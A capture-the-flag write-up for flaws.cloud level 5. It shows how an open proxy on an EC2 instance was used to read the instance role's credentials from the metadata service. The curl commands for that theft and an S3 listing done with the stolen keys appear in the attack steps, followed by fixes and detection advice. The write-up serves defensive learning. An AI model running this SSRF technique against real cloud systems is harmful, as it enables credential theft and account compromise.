# flaws.cloud level 5: SSRF to the metadata service

**Lesson for defenders:** an open proxy on an EC2 instance can be pointed at the instance's own
metadata service. That hands out the instance role's temporary credentials, which the attacker
can then use from anywhere.

| | |
|---|---|
| Weakness | An HTTP proxy that will fetch any URL, including the internal metadata address |
| ATT&CK | T1090 Proxy, T1552.005 Credentials from the Cloud Instance Metadata API, T1078.004 Valid Cloud Accounts |
| Date | 25 December 2026 |

## Root cause

The level 4 EC2 runs a proxy at `/proxy/<host>/<path>`. It does not restrict the host, so it
will fetch `169.254.169.254`, the link-local address of the EC2 metadata service (IMDS). IMDS
returns the credentials of the role attached to the instance. The instance answers IMDSv1,
which is a plain GET with no token, so the proxy can reach it.

## Attack path

The `/proxy/` path is in its own nginx location block with no basic auth, so no password is
needed to use it.

1. Asked the metadata service, through the proxy, for the instance role name:

   ```
   curl 'http://<level4 host>/proxy/169.254.169.254/latest/meta-data/iam/security-credentials/'
   flaws
   ```

2. Read that role's temporary credentials the same way:

   ```
   curl 'http://<level4 host>/proxy/169.254.169.254/latest/meta-data/iam/security-credentials/flaws'
   ```

   It returned an access key, secret key and session token for `assumed-role/flaws`. (Not
   reproduced here; they are short-lived anyway.)

3. Used those credentials from my own machine to list the level 6 bucket, which the `flaws`
   role is allowed to read:

   ```
   aws s3 ls s3://level6-cc4c404a8a8b876167f5e70a7d8c9880.flaws.cloud/
                              PRE ddcc78ff/
   2017-02-27 13:11:07        871 index.html
   ```

   The hidden directory `ddcc78ff/` is the entry to level 6.

   The same role is denied on other buckets, which shows the role was scoped to just what it
   needed. That limited the damage, but did not stop the credential theft.

## Fix

- **Require IMDSv2.** It needs a PUT to get a token first, and sets a hop limit of 1, so a
  simple GET-only SSRF like this proxy cannot reach the credentials. Set
  `HttpTokens=required` on the instance. New launches can be forced to it account-wide.
- **Fix the proxy.** Do not let a web app fetch arbitrary hosts. Block the link-local range
  (`169.254.169.254`) and private ranges, and allow only known destinations.
- **Scope the role tightly** (this one was), so stolen credentials reach as little as possible.

## Detection

- GuardDuty finding `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration` fires when
  credentials that belong to an EC2 role are used from an IP address outside AWS, which is
  exactly what happened here. This is the main signal, and it needs no custom rule.
- In CloudTrail, the tell is an instance role (`assumed-role/<role>/i-...`) making calls from a
  source IP that is not the instance. My [Project 9](https://github.com/Mannraj5/Project-9-Cloud-Detection-Engineering)
  rules do not cover this yet; it is a candidate for a new rule driven by GuardDuty.
